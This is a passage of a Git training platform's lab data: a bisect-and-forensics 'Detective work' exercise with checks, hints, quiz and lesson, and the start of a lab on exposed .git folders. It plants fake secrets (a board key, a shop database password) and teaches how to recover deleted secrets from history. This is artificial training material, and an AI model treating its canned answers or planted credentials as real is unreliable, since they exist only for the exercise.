<td><code>git push --force-with-lease</code></td>
<td>overwrites it only if the server still has what you saw last</td>
</tr>
</tbody></table></div>
<p>Use the second one. If a colleague has pushed a commit to your branch, it says <code>stale info</code> and refuses. Then fetch and look. Protected branches refuse both.</p>
<p>If your push moves the branch only forward, it is a <strong>fast-forward</strong>, and no force is needed. That is the case for all normal work.</p>
<h2 id="s-cherry-pick-copy-one-commit">Cherry-pick: copy one commit</h2>
<p>An old version is still in use and needs one repair, but not everything else from <code>main</code>:</p>
<pre><code class="language-bash">git switch release/1.0
git cherry-pick 7a8b9c0
</code></pre>
<p>This applies the change of that commit as a new one. With <code>-x</code>, Git adds a line to the message that says where it came from. That is the normal way to bring <strong>security fixes</strong> into older versions. It is called a <strong>backport</strong>.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>Rebase, autosquash and cherry-pick write the same files in <code>.git</code> as the real ones. You can look at the list during a stop with <code>cat .git/rebase-merge/git-rebase-todo</code>.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://git-scm.com/book/en/v2/Git-Branching-Rebasing" target="_blank" rel="noopener noreferrer">Pro Git: Rebasing</a></li>
<li><a href="https://git-scm.com/book/en/v2/Git-Tools-Rewriting-History" target="_blank" rel="noopener noreferrer">Pro Git: Rewriting History</a></li>
<li><a href="https://git-scm.com/docs/git-rebase" target="_blank" rel="noopener noreferrer">The manual of git rebase</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"09-detective",title:"Detective work",summary:"A gate opens for the wrong ships since some day in autumn. Forty-eight commits, one of them is guilty. Find it by halving, by searching and by asking the lines.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["git","bisect","pickaxe","blame","forensics"],objectives:["Find the commit that brought a bug with bisect","Let a script do the search","Search content and messages of the whole history","Tell author and committer apart","Write down evidence"],standards:{mitre_attack:["T1213.003","T1070"],nist:["SP 800-86","SP 800-218"],cwe:["CWE-697"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/gate",apps:["terminal","gitgraph","report","editor","files","guide"],open:["gitgraph","terminal"],banner:!1,notify:{title:"From: Mary Oakley",body:"The gate to the inner harbour lets ships through that are too deep. In September, version 1.0 was tested and correct. Nobody knows which change broke it. Please find the commit, and tell me how it could happen.",icon:"report"},git:{repos:[{path:"/home/learner/gate",steps:[{c:"Add the gate rule",by:"paige",days:80,f:{"gate.sh":{mode:"100755",data:`#!/usr/bin/env bash
# gate.sh DEPTH: may a ship with this draught (in cm) pass the gate?
set -euo pipefail
cd "$(dirname "$0")"
. ./limits.conf
if [ "$1" -le "$MAX_DEPTH" ]; then echo open; else echo closed; fi
`},"limits.conf":`# all values in cm
MAX_DEPTH=820
MAX_WIDTH=3200
`,"notes.md":`# Notes
`}},{c:"Explain the units",by:"paige",days:79,f:{"README.md":`# Gate

\`./gate.sh 790\` prints open or closed. All values are in centimetres.
`}},{t:"v1.0",msg:"Tested at the gate by Mary",by:"mary"},{gen:17,file:"notes.md",days:[76,58],by:["martin","lily","paige"],msgs:["Add the log of the shift, day #","Write down the visit of the diver","Correct a date in the notes","Add the phone call of the pilot, number #"],line:"- entry #"},{c:"Add a check for the width",by:"martin",days:57,a:{"limits.conf":`MAX_LENGTH=18000
`}},{gen:8,file:"notes.md",days:[55,47],by:["lily","paige"],msgs:["Add the log of the evening shift, day #","Note the repair of pump #"],line:"- evening #"},{c:"Tidy up the configuration",by:"martin",co:"ops",days:45.5,f:{"limits.conf":`# limits of the inner harbour
MAX_DEPTH=8200
MAX_LENGTH=18000
MAX_WIDTH=3200
`}},{gen:12,file:"notes.md",days:[44,24],by:["martin","paige","lily"],msgs:["Add the log of the night shift, day #","Note the storm, part #"],line:"- night #"},{c:"Send the state of the gate to the board",by:"lily",days:22,a:{"gate.sh":`# key for the board: tp_test_9f3c
`},f:{"send.sh":`#!/usr/bin/env bash
# sends the state to the display in the hall
curl -s -H "X-Key: $BOARD_KEY" http://10.20.4.21/gate -d "$(./gate.sh "$1")"
`}},{c:"Take the key out of the script",by:"lily",days:21.9,r:{"gate.sh":[`# key for the board: tp_test_9f3c
`,""]}},{gen:6,file:"notes.md",days:[19,2],by:["paige","martin"],msgs:["Add the log of the shift, week #"],line:"- week #"}]}],config:{"user.name":"Learner","user.email":"learner@harbourline.lab","init.defaultBranch":"main"}},files:[{path:"/home/learner/ships.txt",age:1,content:`Draught of our ships in cm, measured by the pilot

Kestrel      610
Albatross    790
Cormorant    905   (too deep for the inner harbour)
Heron        810
`}]},report:{title:"What went wrong at the gate?",intro:"Fill in what you have found. Every answer can be proved with a Git command.",fields:[{label:"The subject of the guilty commit",accept:["Tidy up the configuration"],wrong:"Bisect names the first bad commit. Take its subject."},{label:"Which value was changed by mistake?",options:["MAX_DEPTH","MAX_WIDTH","MAX_LENGTH"],accept:["MAX_DEPTH"],wrong:"Look at git show for that commit, also at the lines with a minus."},{label:"Its value before",accept:["820","820 cm","8.20 m"],wrong:"The line with the minus shows it."},{label:"What probably happened?",options:["Somebody attacked the gate","A slip of the finger or a mix-up of cm and mm","The disk was broken"],accept:["A slip of the finger or a mix-up of cm and mm"],wrong:"820 cm are 8200 mm. The rest of the commit is harmless."},{label:"What would have stopped it?",options:["A longer password","A test that runs for every change, and a review","Fewer commits"],accept:["A test that runs for every change, and a review"],wrong:"Think of lab 7."}],success:"Mary can repair the gate with one revert, and she adds your test script to the checks."},checks:[{id:"bug",title:"Run `./gate.sh` with the draught of Cormorant, from `~/ships.txt`. What does it print? It should say closed",type:"answer_submitted",prompt:"One word",accept:["open"],see:{t:"Bisect: halve the problem",id:"s-bisect-halve-the-problem"},near:[{k:"ans",v:"closed",html:"That would be right. What does it really print, on <code>main</code>, for 905?"}],hints:["The file <code>~/ships.txt</code> has the numbers. Cormorant needs 905 cm.","<code>./gate.sh 905</code>","It prints <strong>open</strong>, and that is wrong."],learnHtml:"Every investigation starts with a test that shows the problem reliably. A ship with 905 cm of draught is too deep for a gate with 820 cm.",answer:{v:"open"},titleHtml:"Run <code>./gate.sh</code> with the draught of Cormorant, from <code>~/ships.txt</code>. What does it print? It should say closed"},{id:"good",title:"Check that version `v1.0` was right: go there and run the same test",type:"simulated_state",condition:"said(/gate\\.sh 905/, /closed/)",see:{t:"Bisect: halve the problem",id:"s-bisect-halve-the-problem"},near:[{k:"cmd",re:"^git switch v1.0",fl:"",html:"That is a tag, not a branch. Add <code>--detach</code>."},{k:"if",cond:"detached(/home/learner/gate)",html:"You are at an old version. Now run <code>./gate.sh 905</code>."}],hints:["Go to the tag, without a branch: <code>git switch --detach v1.0</code>.","Then run the same command again.","<code>git switch --detach v1.0</code>, then <code>./gate.sh 905</code>. Go back with <code>git switch main</code>."],learnHtml:"Bisect needs one version that really works. Mary says that 1.0 was tested. Do not believe it, test it. If good was not good, the whole search is worthless.",answer:{cmds:["git switch --detach v1.0","./gate.sh 905","git switch main"]},titleHtml:"Check that version <code>v1.0</code> was right: go there and run the same test"},{id:"num",title:"How many commits are between `v1.0` and `main`?",type:"answer_submitted",prompt:"Number",accept:["47"],see:{t:"Bisect: halve the problem",id:"s-bisect-halve-the-problem"},near:[{k:"ans",v:"49",html:"That is the whole history. Only count what came after <code>v1.0</code>: <code>v1.0..main</code>."}],hints:["Two dots between the names, and a count.","<code>git rev-list --count v1.0..main</code>, or <code>git log --oneline v1.0..main | wc -l</code>.","There are <strong>47</strong>."],learnHtml:"Reading all these changes one after the other would take an hour, and at number 30 you would no longer read carefully.",answer:{v:"47"},titleHtml:"How many commits are between <code>v1.0</code> and <code>main</code>?"},{id:"start",title:"Start a bisect: `main` is bad, `v1.0` is good",type:"simulated_state",condition:"exists(/home/learner/gate/.git/BISECT_START) && ref(/home/learner/gate, refs/bisect/bad)",see:{t:"Bisect: halve the problem",id:"s-bisect-halve-the-problem"},near:[{k:"cmd",re:"^git bisect start v1.0 main",fl:"",html:"The other way round: first the bad one, then the good one. <code>git bisect reset</code>, and again: <code>git bisect start main v1.0</code>."},{k:"if",cond:"exists(/home/learner/gate/.git/BISECT_START)",html:"Started. Now say <code>git bisect bad main</code> and <code>git bisect good v1.0</code>."}],hints:["<code>git bisect start</code>, then the two statements. Or all in one line.","In one line, bad comes first: <code>git bisect start main v1.0</code>.","<code>git bisect start main v1.0</code>"],learnHtml:"You tell Git the two ends. It goes to the middle at once and tells you how many steps are left.",answer:{cmds:["git bisect start main v1.0"]},titleHtml:"Start a bisect: <code>main</code> is bad, <code>v1.0</code> is good"},{id:"hunt",title:"Test each version that Git offers, and say good or bad, until it names the first bad commit",type:"simulated_state",condition:"git-bisect-found ~ /^0aeed7d/",see:{t:"Bisect: halve the problem",id:"s-bisect-halve-the-problem"},near:[{k:"if",cond:"git-bisect-found && !git-bisect-found ~ /^0aeed7d/",html:"Git found another commit, so one of your answers was wrong. <code>git bisect reset</code>, start again, and test every stop with <code>./gate.sh 905</code>."},{k:"if",cond:"!exists(/home/learner/gate/.git/BISECT_START) && !git-bisect-found",html:"The bisect is not running. <code>git bisect start main v1.0</code>."},{k:"cmd",re:"^\\.\\/gate\\.sh",fl:"",html:"Now tell Git what you saw: closed is <code>git bisect good</code>, open is <code>git bisect bad</code>."},{k:"cmd",re:"^git bisect (good|bad)",fl:"",html:"Git has moved to the next version. Test again: <code>./gate.sh 905</code>."}],hints:["<code>./gate.sh 905</code>. If it says closed, type <code>git bisect good</code>. If it says open, type <code>git bisect bad</code>.","Repeat that until Git says: is the first bad commit.","You can do both in one line: <code>if ./gate.sh 905 | grep -q closed; then git bisect good; else git bisect bad; fi</code>. Arrow up and Enter repeats it."],learnHtml:"At each stop you do the same two things: run the test, tell Git the result. Closed is good, open is bad. Do not try to guess from the message of the commit. The guilty one has a harmless name.",answer:{cmds:["if ./gate.sh 905 | grep -q closed; then git bisect good; else git bisect bad; fi","if ./gate.sh 905 | grep -q closed; then git bisect good; else git bisect bad; fi","if ./gate.sh 905 | grep -q closed; then git bisect good; else git bisect bad; fi","if ./gate.sh 905 | grep -q closed; then git bisect good; else git bisect bad; fi","if ./gate.sh 905 | grep -q closed; then git bisect good; else git bisect bad; fi","if ./gate.sh 905 | grep -q closed; then git bisect good; else git bisect bad; fi"]},titleHtml:"Test each version that Git offers, and say good or bad, until it names the first bad commit"},{id:"reset",title:"Finish the bisect, so that you are back on `main`",type:"simulated_state",condition:"git-bisect-found ~ /^0aeed7d/ && notbusy(/home/learner/gate) && onbranch(/home/learner/gate, main)",see:{t:"Bisect: halve the problem",id:"s-bisect-halve-the-problem"},near:[{k:"cmd",re:"^git switch main",fl:"",html:"That brings you back, but Git still thinks that a bisect is running. <code>git bisect reset</code>."}],hints:["One word after <code>git bisect</code>.","<code>git bisect reset</code>"],learnHtml:"During a bisect you stand on an old version. If you forget that and go on working, you get very strange results. This command also removes all notes of the search.",answer:{cmds:["git bisect reset"]},titleHtml:"Finish the bisect, so that you are back on <code>main</code>"},{id:"script",title:"Now the lazy way. Write a script `~/test-gate.sh` that ends with exit code 0 when 905 is closed, and with 1 when it is open",type:"simulated_state",condition:"exists(/home/learner/test-gate.sh) && has(/home/learner/test-gate.sh, /905[\\s\\S]*(closed|open)/)",see:{t:"Let a script do it",id:"s-let-a-script-do-it"},near:[{k:"if",cond:"exists(/home/learner/gate/test-gate.sh)",html:"The script is inside the repository. Move it out: <code>mv test-gate.sh ~/</code>."}],hints:["Two lines: the shebang, and a line that runs the gate and looks for closed.","The second line is <code>./gate.sh 905 | grep -q closed</code>. Do not forget to make the file executable.","<code>printf &#39;#!/usr/bin/env bash\\n./gate.sh 905 | grep -q closed\\n&#39; &gt; ~/test-gate.sh</code>, then <code>chmod +x ~/test-gate.sh</code>."],learnHtml:"A script answers with its exit code. In this one, <code>grep -q</code> prints nothing and only says whether it has found the word. The script must be outside of the repository, because Git changes all files in there during the search.",answer:{cmds:["printf '#!/usr/bin/env bash\\n./gate.sh 905 | grep -q closed\\n' > ~/test-gate.sh","chmod +x ~/test-gate.sh"]},titleHtml:"Now the lazy way. Write a script <code>~/test-gate.sh</code> that ends with exit code 0 when 905 is closed, and with 1 when it is open"},{id:"auto",title:"Let Git run the whole search with your script",type:"simulated_state",condition:"git-bisect == run && git-bisect-found ~ /^0aeed7d/ && typed(/git bisect run/)",see:{t:"Let a script do it",id:"s-let-a-script-do-it"},near:[{k:"if",cond:"!mode(/home/learner/test-gate.sh, 755) && !mode(/home/learner/test-gate.sh, 775) && !mode(/home/learner/test-gate.sh, 700)",html:"The script is not executable. <code>chmod +x ~/test-gate.sh</code>."},{k:"if",cond:"git-bisect == run && !git-bisect-found ~ /^0aeed7d/",html:"Git found another commit. Your script gives the wrong exit code: it must be 0 when <code>./gate.sh 905</code> says closed, and 1 when it says open."},{k:"cmd",re:"^git bisect run",fl:"",html:"If Git says that you must start first: <code>git bisect start main v1.0</code>."}],hints:["Start as before, then <code>git bisect run</code> and your script.","<code>git bisect start main v1.0</code>, then <code>git bisect run ~/test-gate.sh</code>.","At the end, <code>git bisect reset</code>."],learnHtml:"The same search, without you. With a slow test you could go to lunch. Teams run this at night on projects with thousands of commits.",answer:{cmds:["git bisect start main v1.0","git bisect run ~/test-gate.sh","git bisect reset"]},titleHtml:"Let Git run the whole search with your script"},{id:"who",title:"The guilty commit has an author, and another person has put it into the history. Who is the committer?",detail:"`git show --format=fuller`",type:"answer_submitted",prompt:"Name",accept:["Harbourline Ops","ops"],see:{t:"Author and committer",id:"s-author-and-committer"},near:[{k:"ans",v:"Martin Olson",html:"He is the author. Who is the committer? Use <code>--format=fuller</code>."},{k:"ans",v:"Martin",html:"He is the author. Who is the committer? Use <code>--format=fuller</code>."}],hints:["<code>git show</code> prints only the author. There is a fuller format.","<code>git log --grep=&quot;Tidy up&quot; --format=fuller</code>","After Commit stands <strong>Harbourline Ops</strong>."],learnHtml:"Martin wrote the change, but somebody else put it into the history. That is normal, for example after a rebase. For your questions it means: there are two people who may remember something.",answer:{v:"Harbourline Ops"},titleHtml:"The guilty commit has an author, and another person has put it into the history. Who is the committer?",detailHtml:"<code>git show --format=fuller</code>"},{id:"pick",title:"Find the same commit without a test: search the history for the commits that changed a line with `MAX_DEPTH` in it",detail:"`git log -G` takes a pattern.",type:"simulated_state",condition:"said(/^git log .*-[GS]/, /Tidy up the configuration/)",see:{t:"Search the history",id:"s-search-the-history"},near:[{k:"cmd",re:`^git log .*-S ?['"]?MAX_DEPTH['"]?( |$)`,fl:"",html:"<code>-S</code> counts how often the text appears. MAX_DEPTH was there before and after, so it stays silent. Use <code>-G</code>."},{k:"cmd",re:"^git log .*--grep",fl:"",html:"<code>--grep</code> looks into the messages. For changed lines, use <code>-G</code>."}],hints:["<code>git log -G</code>, a pattern, and perhaps <code>--oneline</code>.","The pattern can be the name of the setting: <code>MAX_DEPTH</code>.","<code>git log --oneline -G MAX_DEPTH -- limits.conf</code>"],learnHtml:"If you already suspect a line, you do not need a test at all. <code>-G</code> lists every commit in which a changed line matches the pattern. It takes less than a second, also for ten years.",answer:{cmds:["git log --oneline -G MAX_DEPTH -- limits.conf"]},titleHtml:"Find the same commit without a test: search the history for the commits that changed a line with <code>MAX_DEPTH</code> in it",detailHtml:"<code>git log -G</code> takes a pattern."},{id:"key",title:"In the last weeks, a key stood in one of the scripts for some hours. Which word starts it, up to the second underscore?",type:"answer_submitted",prompt:"xx_xxxx",accept:["tp_test","tp_test_"],see:{t:"Search the history",id:"s-search-the-history"},near:[{k:"cmd",re:"^(git )?grep",fl:"",html:"<code>grep</code> sees only the files of today. The key is gone there. Search the history: <code>git log -p -i -G &#39;key for&#39;</code>."}],hints:["You know that it is called a key. Search the changes, not the files.","<code>git log -p -i -G &#39;key for&#39;</code> shows the commits and the lines.","The line is: key for the board: tp_test_9f3c. The start is <strong>tp_test</strong>."],learnHtml:"Lily noticed it herself and took it out some hours later. That was good, but the history has not forgotten. In lab 13, you learn what has to happen then. Here you only prove that you can find it.",answer:{v:"tp_test"},titleHtml:"In the last weeks, a key stood in one of the scripts for some hours. Which word starts it, up to the second underscore?"},{id:"rep",title:"Fill in the report",type:"simulated_state",condition:"report.ok",see:{t:"A repository as evidence",id:"s-a-repository-as-evidence"},near:[{k:"cmd",re:"^git show",fl:"",html:"Compare the lines with a minus and those with a plus. Which value is not the same?"}],hints:["Open the Incident Report on the desktop. Look at the guilty commit once more: <code>git show &#39;:/^Tidy up&#39;</code>.","The lines with minus and plus show that one of the values got one zero more.","Fill in: Tidy up the configuration, MAX_DEPTH, 820, a slip of the finger, a test and a review."],learnHtml:"A good report separates facts from guesses, and asks what would have stopped the mistake. Nobody has to be punished for a zero.",answer:{steps:["Fill in: Tidy up the configuration, MAX_DEPTH, 820, a slip of the finger, a test and a review."]},titleHtml:"Fill in the report"}],flags:[],quiz:[{id:"q1",prompt:"There are 1,000 commits between good and bad. How many tests does bisect need, roughly?",options:["10","500","100","1,000"],correct:0,explanation:"Each test halves the rest: 1000, 500, 250 and so on. After 10 steps, one commit is left.",promptHtml:"There are 1,000 commits between good and bad. How many tests does bisect need, roughly?",optionsHtml:["10","500","100","1,000"],explHtml:"Each test halves the rest: 1000, 500, 250 and so on. After 10 steps, one commit is left."},{id:"q2",prompt:"In a script for `git bisect run`, what does exit code 125 mean?",options:["This version is good, but the test was too slow","Stop the search","The test is very bad, stop at once","This version cannot be tested, skip it"],correct:3,explanation:"For example because it does not compile. 0 is good, 1 to 124 and 126 to 127 mean bad, and 128 or more stops everything.",promptHtml:"In a script for <code>git bisect run</code>, what does exit code 125 mean?",optionsHtml:["This version is good, but the test was too slow","Stop the search","The test is very bad, stop at once","This version cannot be tested, skip it"],explHtml:"For example because it does not compile. 0 is good, 1 to 124 and 126 to 127 mean bad, and 128 or more stops everything."},{id:"q3",prompt:"Author and committer of a commit are different. Is that suspicious?",options:["Yes, if the dates are different as well","No, rebase and cherry-pick do that too","Yes, because only an attacker can change one of them","No, because Git never shows it"],correct:1,explanation:"It tells you that somebody else applied the change. Ask that person too. Remember that both names can be typed freely.",promptHtml:"Author and committer of a commit are different. Is that suspicious?",optionsHtml:["Yes, if the dates are different as well","No, rebase and cherry-pick do that too","Yes, because only an attacker can change one of them","No, because Git never shows it"],explHtml:"It tells you that somebody else applied the change. Ask that person too. Remember that both names can be typed freely."},{id:"q4",prompt:"You are a witness in an investigation. What do you do first with the repository?",options:["Delete the old branches","Run `git gc`, so that the repository is small and tidy","Rebase it, so that the history is easy to read","Make a complete copy, and work in another one"],correct:3,explanation:"Lost commits and the reflog are evidence. Commands that tidy up can destroy them. The reflog is only in the original folder, so copy the folder too.",promptHtml:"You are a witness in an investigation. What do you do first with the repository?",optionsHtml:["Delete the old branches","Run <code>git gc</code>, so that the repository is small and tidy","Rebase it, so that the history is easy to read","Make a complete copy, and work in another one"],explHtml:"Lost commits and the reflog are evidence. Commands that tidy up can destroy them. The reflog is only in the original folder, so copy the folder too."},{id:"q5",prompt:"`git blame` shows a commit called Reformat all files on every line. What helps?",options:["Nothing, because blame always shows the last commit","Blame the version before it, or use `--ignore-rev`","Delete the commit","Ask the author of that commit, he wrote every line"],correct:1,explanation:"One big formatting commit hides the real authors. Projects keep a list of such commits, so that blame can skip them.",promptHtml:"<code>git blame</code> shows a commit called Reformat all files on every line. What helps?",optionsHtml:["Nothing, because blame always shows the last commit","Blame the version before it, or use <code>--ignore-rev</code>","Delete the commit","Ask the author of that commit, he wrote every line"],explHtml:"One big formatting commit hides the real authors. Projects keep a list of such commits, so that blame can skip them."}],groups:[{title:"See the problem",checks:["bug","good","num"]},{title:"Halve it",checks:["start","hunt","reset"]},{title:"Let it work",checks:["script","auto"]},{title:"Ask the history",checks:["who","pick","key","rep"]}],walk:`<ol>
<li>See the bug with your own eyes.</li>
<li>Check that <code>v1.0</code> was right.</li>
<li>Count the commits.</li>
<li>Start the bisect.</li>
<li>Test and answer until it is found.</li>
<li>Reset.</li>
<li>Write a test script.</li>
<li>Let <code>git bisect run</code> do it all again.</li>
<li>Look at author and committer.</li>
<li>Find the same commit with <code>git log -G</code>.</li>
<li>Find the key that was there for some hours.</li>
<li>Fill in the report.</li>
</ol>
`,lessonHtml:`<p>Something is broken, and nobody knows since when. Or a secret has leaked, and you want to know through whose hands it went. A repository is an excellent witness: it has seen every change. You need to ask the right questions.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Find the commit that broke something, in very few steps</li>
<li>Let a script do the work</li>
<li>Search contents and messages of all commits</li>
<li>The difference between author and committer</li>
<li>Treat a repository as evidence</li>
</ul>
<h2 id="s-bisect-halve-the-problem">Bisect: halve the problem</h2>
<p>You know one version that works (<strong>good</strong>) and one that does not (<strong>bad</strong>). Between them are 47 commits. You do not try them all. You try the middle one. If it is good, the culprit is in the newer half, otherwise in the older half. Six tests are enough.</p>
<pre><code class="language-bash">git bisect start
git bisect bad              # the current version is broken
git bisect good v1.0        # this one worked
</code></pre>
<p>Git checks out a commit in the middle and says how much is left:</p>
<pre><code>Bisecting: 23 revisions left to test after this (roughly 5 steps)
[3f2a1b0...] Add the log of the evening shift, day 5
</code></pre>
<p>Test this version. Then say what you saw, and only that: <code>git bisect good</code> or <code>git bisect bad</code>. Git offers the next one. At the end:</p>
<pre><code>8c1d2e3... is the first bad commit
</code></pre>
<p><code>git bisect reset</code> brings you back to your branch. Do not forget it, or you keep working on an old version.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>git bisect start BAD GOOD</code></td>
<td>everything in one line, for example <code>start main v1.0</code></td>
</tr>
<tr>
<td><code>git bisect skip</code></td>
<td>this version cannot be tested</td>
</tr>
<tr>
<td><code>git bisect log</code></td>
<td>what you have said so far</td>
</tr>
<tr>
<td><code>git bisect reset</code></td>
<td>finish</td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Commits</th>
<th>Tests</th>
</tr>
</thead>
<tbody><tr>
<td>50</td>
<td>about 6</td>
</tr>
<tr>
<td>1,000</td>
<td>about 10</td>
</tr>
<tr>
<td>100,000</td>
<td>about 17</td>
</tr>
</tbody></table></div>
<h2 id="s-let-a-script-do-it">Let a script do it</h2>
<p>If a command can tell good from bad, Git runs the whole search alone:</p>
<pre><code class="language-bash">git bisect start main v1.0
git bisect run ~/test-gate.sh
</code></pre>
<p>The script answers with its <strong>exit code</strong>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Exit code</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>0</td>
<td>good</td>
</tr>
<tr>
<td>1 to 127, except 125</td>
<td>bad</td>
</tr>
<tr>
<td>125</td>
<td>cannot be tested, skip</td>
</tr>
</tbody></table></div>
<p>A small example. <code>grep -q</code> finds the word or not, and its exit code is the answer:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
./gate.sh 905 | grep -q closed
</code></pre>
<p>Keep the script <strong>outside</strong> of the repository. Otherwise it changes or disappears when Git goes to older versions.</p>
<h2 id="s-search-the-history">Search the history</h2>
<p>Sometimes you know a text and want its story.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>When did this text appear or disappear?</td>
<td><code>git log -S &#39;text&#39; --oneline</code></td>
</tr>
<tr>
<td>When was a line changed that looks like this?</td>
<td><code>git log -G &#39;MAX_DEPTH&#39; --oneline</code></td>
</tr>
<tr>
<td>The same, with the changes</td>
<td>add <code>-p</code></td>
</tr>
<tr>
<td>In all branches, also old ones</td>
<td>add <code>--all</code></td>
</tr>
<tr>
<td>What happened to these lines?</td>
<td><code>git log -L 1,5:limits.conf</code></td>
</tr>
<tr>
<td>Who touched this file, and when?</td>
<td><code>git log --stat -- limits.conf</code></td>
</tr>
<tr>
<td>Which message mentions it?</td>
<td><code>git log --grep=&#39;depth&#39; -i</code></td>
</tr>
</tbody></table></div>
<p>The difference between <code>-S</code> and <code>-G</code>: <code>-S</code> counts how often the text appears and shows commits where the number changes. <code>-G</code> shows every commit in which a <strong>changed line</strong> matches. If a line is only moved, <code>-S</code> stays silent and <code>-G</code> reports it.</p>
<p>Both find secrets that were deleted long ago. Tools that search repositories for leaked keys do the same, for thousands of patterns.</p>
<h2 id="s-author-and-committer">Author and committer</h2>
<p>Each commit has two persons and two dates:</p>
<pre><code class="language-bash">git show --format=fuller 8c1d2e3
</code></pre>
<pre><code>Author:     Martin Olson &lt;martin@harbourline.lab&gt;
AuthorDate: Sat Oct 3 21:14:06 2026 +0000
Commit:     Harbourline Ops &lt;ops@harbourline.lab&gt;
CommitDate: Sat Oct 3 21:14:06 2026 +0000
</code></pre>
<p>The <strong>author</strong> wrote the change. The <strong>committer</strong> put it into this history: by a rebase, a cherry-pick, a patch from an email, or the merge button of a website. Different names are normal.</p>
<p>All four fields are only text and can be faked. Better evidence:</p>
<ul>
<li>a valid <strong>signature</strong> (lab 11),</li>
<li>the <strong>logs of the hosting site</strong>: who pushed what, from which address, at which time (lab 14),</li>
<li>other people&#39;s copies. Their <code>origin/main</code> in the reflog shows what the server had, and when.</li>
</ul>
<h2 id="s-a-repository-as-evidence">A repository as evidence</h2>
<ol>
<li>Copy the whole folder first, with <code>cp -a</code> or as an archive. The reflog and lost commits are only there.</li>
<li>Work in the copy. Never run <code>git gc</code> or <code>git prune</code> in the original.</li>
<li>Write down the full hashes. A hash is a fingerprint of the content and of all history before it.</li>
<li><code>git fsck --lost-found</code> lists commits that no name reaches any more.</li>
<li>Write down facts and guesses separately. <em>The commit changes 820 to 8200</em> is a fact. <em>He mixed up cm and mm</em> is a guess.</li>
</ol>
<p>And stay friendly. The purpose is to understand how a mistake could pass, not to find somebody to blame.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>The report window belongs to the lab. In real life this is a ticket, or a document called <strong>post-mortem</strong>.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://git-scm.com/book/en/v2/Git-Tools-Debugging-with-Git" target="_blank" rel="noopener noreferrer">Pro Git: Debugging with Git</a></li>
<li><a href="https://git-scm.com/docs/git-bisect" target="_blank" rel="noopener noreferrer">The manual of git bisect</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/86/final" target="_blank" rel="noopener noreferrer">NIST SP 800-86, Guide to Integrating Forensic Techniques into Incident Response</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"10-inside-git",title:"Inside .git",summary:"Open the hidden folder, make a commit without git commit, bring back a branch that nobody can find, and see why a website must never publish this folder.",track:"core",difficulty:"advanced",estimated_minutes:55,tags:["git","objects","internals","recovery","exposure"],objectives:["Explain blob tree commit and tag","Follow a commit down to the bytes of a file","Build a commit by hand","Repair and recover","Recognise an exposed .git folder"],standards:{cwe:["CWE-527","CWE-538"],owasp:["A05:2021"],mitre_attack:["T1213.003","T1595.003"],nist:["SP 800-218"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","gitgraph","files","hex","guide"],open:["gitgraph","terminal"],banner:!1,notify:{title:"From: Mary Oakley",body:"Two things. Lily deleted a branch with two days of work, and the reflog is empty because she cleaned it. And a customer wrote that he can read our source code on the website. How is that possible?",icon:"report"},git:{show:"/home/learner/berth-board",repos:[{path:"/home/learner/berth-board",days:1,noreflog:!0,steps:[{c:"Add the berth list",by:"mary",days:30,f:{"berths.csv":`berth,ship
1,Albatross
2,Sandpiper
`,"README.md":`# Berth board
`}},{c:"Add the tools",by:"paige",days:20,f:{"tools/show.sh":{mode:"100755",data:`#!/usr/bin/env bash
column -t -s, berths.csv
`},"tools/README.md":`# Berth board
`}},{t:"v1.0",msg:"First version",by:"mary"},{b:"tide-clock",by:"lily"},{c:"Start the tide clock",by:"lily",days:4,f:{"clock.sh":`#!/usr/bin/env bash
echo tide
`}},{c:"Finish the tide clock",by:"lily",days:3,f:{"clock.sh":`#!/usr/bin/env bash
# the tide clock, two days of work
echo "high tide at 05:58"
`}},{sw:"main",by:"mary"},{del:"tide-clock"},{c:"Add berth 3",by:"mary",days:2,a:{"berths.csv":`3,Kestrel
`}}]},{path:"/srv/www/shop",owner:"learner",steps:[{c:"Start of the shop",by:"martin",days:50,f:{"index.html":`<h1>Harbourline shop</h1>
<p>Ropes, knots and coffee.</p>
`,"config.php":`<?php
$db_user = 'shop';
$db_pass = 'lobster-pot-17';
`}},{c:"Move the password out of the code",by:"martin",days:49,f:{"config.php":`<?php
$db_user = 'shop';
$db_pass = getenv('DB_PASS');
`}}]}]},files:[{path:"/home/learner/mail-from-customer.txt",age:1,content:`Hello, I like your ropes. By the way: https://shop.example/.git/HEAD works in my browser.
Is that intended? Greetings, Dana Whitlock
`},{path:"/home/learner/shop.conf",age:50,content:`server {
    listen 80;
    server_name shop.example;
    root /srv/www/shop;
    index index.html;

    location / {
        try_files $uri $uri/ =404;
    }
}
